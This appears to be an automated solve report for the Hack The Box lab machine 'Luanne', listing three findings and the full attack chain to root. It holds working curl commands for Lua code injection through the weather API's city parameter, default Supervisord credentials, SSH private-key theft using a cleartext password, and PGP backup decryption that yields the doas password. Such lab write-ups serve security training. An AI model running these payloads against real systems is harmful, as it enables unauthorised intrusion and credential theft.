# Luanne (HTB machine 302)

- **Difficulty** 51 (Easy), Other
- **Started** 2026-11-27T16:25:51Z, IP `10.129.138.161`
- **ArTeX task** 147
- **User flag** `ea5f0ce6a917b0be1eabc7f9218febc0` — accepted
- **Root flag** `7a9b5c206e8e8ba09bb99bd113675f66` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 124 blobs referencing `10.129.138.161`.
- ArTeX task `147`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **critical** — Unauthenticated Lua code injection in weather API (city parameter) leads to RCE as _httpd (finding #297, `command_injection`)
  - **medium** — Supervisor process manager on 9001 protected only by default credentials user:123 (finding #298, `default_credentials`)
  - **medium** — Local root escalation: doas password recoverable from PGP-encrypted backup readable by r.michaels (finding #299, `privilege_escalation`)

## Evidence-backed expansion

### Enumeration

- Asset: 10.129.138.161 (HTB "Luanne"), TCP/80 nginx/1.19.0 → NetBSD httpd on 127.0.0.1:3000, started with -L weather /usr/local/webapi/weather.lua -U _httpd, document root /var/www. (finding #297)
- Interface: GET /weather/forecast, query parameter city (the non-valid-city error branch at /usr/local/webapi/weather.lua:49). (finding #297)
- Version/instance: deployed/production copy of the script; the development copy served on 127.0.0.1:3001 is reported (publicly documented for this box) to use direct string concatenation instead of load(), but this report only claims what was measured against the … (finding #297)
- Secondary exposure from the same handler: internal file paths and line numbers are leaked in the 500 body (information disclosure). (finding #297)
- Asset: 10.129.138.161 (HTB "Luanne", NetBSD), TCP 9001/tcp, service Medusa/1.12 (Supervisord 3.8, /usr/pkg/bin/python3.8 /usr/pkg/bin/supervisord-3.8). (finding #298)
- Interface: Supervisord [inet_http_server] HTTP UI and its XML-RPC backend (/index.html, /tail.html, /logtail/*). (finding #298)
- Credential: shipped default user:123. root:123 is not valid. (finding #298)
- Related asset ids: 2098 (host), 2103 (the 9001 service). (finding #298)
- Asset: 10.129.138.161 (luanne.htb), NetBSD 9.0. (finding #299)
- Account: r.michaels (uid=1000, gid=100(users)). (finding #299)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #297 (critical, `command_injection`) — Unauthenticated Lua code injection in weather API (city parameter) leads to RCE as _httpd**
- **Attack path:** The NetBSD httpd Lua handler /usr/local/webapi/weather.lua builds the "unknown city" error response by string.format-ing the raw city query value into a Lua source string and then calling load(json)() (i.e. eval). A payload such as city=') os.execute('id') -- escapes the string/call, executes an arbitrary OS command in the _httpd worker (uid=24), and the command's stdout is returned in the HTTP 500 body. The handler is reachable without authentication even though the site root is HTTP-Basic protected.
- **Reproduction / commands:** (1) Baseline — the handler works and leaks the city name on failure: curl -s "http://10.129.138.161/weather/forecast?city=London" → 200 with a five-day JSON forecast. (2) Confirm the value is interpolated into Lua code (quote breaks the string): curl -s -i "http://10.129.138.161/weather/forecast?city='" → HTTP/1.1 500 Error and body <br>Lua error: /usr/local/webapi/weather.lua:49: attempt to call a nil value. (3) Execute a command (PoC): curl -s -G --data-urlencode "city=') os.execute('id') --" http://10.129.138.161/weather/forecast → {"code": 500,"error": "unknown city: uid=24(_httpd) gid=24(_httpd) groups=24(_httpd)} (4) Read a file as _httpd: curl -s -G --data-urlencode "city=') os.execute('cat /var/www/.htpasswd') --" http://10.129.138.161/weather/forecast → {"code": 500,"error": "unknown city: webapi_user:<hash omitted>

**Finding #298 (medium, `default_credentials`) — Supervisor process manager on 9001 protected only by default credentials user:123**
- **Attack path:** The Supervisord process-manager web UI on 10.129.138.161:9001 (Medusa/1.12 HTTP server) is reachable from the internet and accepts the shipped default credentials user:123. Any unauthenticated attacker can therefore log in to the supervisor status dashboard, enumerate every managed program with its PID, read the programs' captured stdout/stderr, and trigger restart/stop/clearlog actions.
- **Reproduction / commands:** (1) Confirm the service and its auth challenge (no credentials): curl -s -i --noproxy '*' http://10.129.138.161:9001/ Expected: HTTP/1.1 401 Unauthorized, Server: Medusa/1.12, WWW-Authenticate: Basic realm="default". (2) Log in with the shipped default credential and confirm 200: curl -s -o /dev/null -w '%{http_code}\n' --noproxy '*' -u user:123 http://10.129.138.161:9001/ (3) Verify the credential is account-specific (control check): curl -s -o /dev/null -w '%{http_code}\n' --noproxy '*' -u root:123 http://10.129.138.161:9001/ # -> 401 (4) Read the managed-process inventory and its live ps disclosure: curl -s --noproxy '*' -u user:123 http://10.129.138.161:9001/index.html curl -s --noproxy '*' -u user:123 'http://10.129.138.161:9001/tail.html?processname=processes'

**Finding #299 (medium, `privilege_escalation`) — Local root escalation: doas password recoverable from PGP-encrypted backup readable by r.michaels**
- **Attack path:** After compromising the low-privileged web account, the host's only interactive user r.michaels was reached over SSH (private key exposed on the internal httpd at 127.0.0.1:3001). On that account a password-protected doas rule grants full root execution, and the required password is recoverable from a stale, PGP-encrypted backup stored in the same user's home directory, decryptable with the PGP keyrings that r.michaels can also read. Result: uid=0(root) and /root/root.txt.
- **Reproduction / commands:** (1) From the _httpd shell, exfiltrate the SSH key: curl -s -u webapi_user:iamthebest http://127.0.0.1:3001/~r.michaels/id_rsa Save it as id_rsa (OpenSSH format, begins private-key header). (2) Log in over SSH as r.michaels using that key (passwordless). Confirm the account: id; hostname; ls -la; ls -la backups → uid=1000(r.michaels), luanne.htb, and backups/devel_backup-2020-09-16.tar.gz.enc (-r--------). (3) Decrypt the backup with netpgp, which uses the keyrings in ~/.gnupg and needs no passphrase: <redacted> backups && netpgp --decrypt --output=/tmp/lu.tar.gz devel_backup-2020-09-16.tar.gz.enc (4) Extract and read the stale .htpasswd: <redacted> /tmp && tar xzf lu.tar.gz && find /tmp -name ".htpasswd" -exec cat {} \; → webapi_user:<hash omitted>

### Privilege escalation

- **Finding #297 (critical) — Unauthenticated Lua code injection in weather API (city parameter) leads to RCE as _httpd:** The NetBSD httpd Lua handler /usr/local/webapi/weather.lua builds the "unknown city" error response by string.format-ing the raw city query value into a Lua source string and then calling load(json)() (i.e. eval). A payload such as city=') os.execute('id') -- escapes the string/call, executes an arbitrary OS command in the _httpd worker (uid=24), and the command's stdout is returned in the HTTP 500 body. The handler is reachable without authentication even though the site …
- **Finding #299 (medium) — Local root escalation: doas password recoverable from PGP-encrypted backup readable by r.michaels:** After compromising the low-privileged web account, the host's only interactive user r.michaels was reached over SSH (private key exposed on the internal httpd at 127.0.0.1:3001). On that account a password-protected doas rule grants full root execution, and the required password is recoverable from a stale, PGP-encrypted backup stored in the same user's home directory, decryptable with the PGP keyrings that r.michaels can also read. Result: uid=0(root) and /root/root.txt.

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 302).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=147` has status `done`, completed `2026-11-27T16:38:02.851998+00:00`.
- Findings recorded for this task: 3 (finding IDs #297, #298, #299).
- Measured impact recorded in finding reports: #297: Evidence basis: executed live against 10.129.138.161 on 2026-11-27 (16:26–16:32 UTC); worker-trace steps 67791, 67799, 67803, 67822, 67838, 67857, 67860/67861, 67865, 67885. Payload shapes attempted on the city parameter: 4. Shell-metacharacter variants (London;id, Londonid … | #298: Executed live against 10.129.138.161 during this report: 1 of 3 tested authentication variants succeeded: anonymous → 401, root:123 → 401, user:123 → 200. So exactly one credential pair of the tested set is the shipped default and it is account-specific (user), which is …

### Source references

- Queue entry: `notes/queue.json` (id 302, slug `luanne-302`, state `solved`, retired `true`).
- Task record: `data/tasks/147/` (18 files; task name `HTB Luanne (10.129.138.161)`).
- Local ARTEX task DB findings: #297, #298, #299.
- Captured transcripts: `data/transcripts/conv-298.jsonl`, `data/transcripts/conv-299.jsonl`, `data/transcripts/conv-300.jsonl`, `data/transcripts/exp147-planner.jsonl`, `data/transcripts/exp147-worker-i1873.jsonl`, `data/transcripts/exp147-worker-i1880.jsonl`, `data/transcripts/exp147-worker-i1882.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 124 blobs referencing `10.129.138.161`.
- Historical ARTEX run log: `.work/logs/box-302.log` (main checkout).
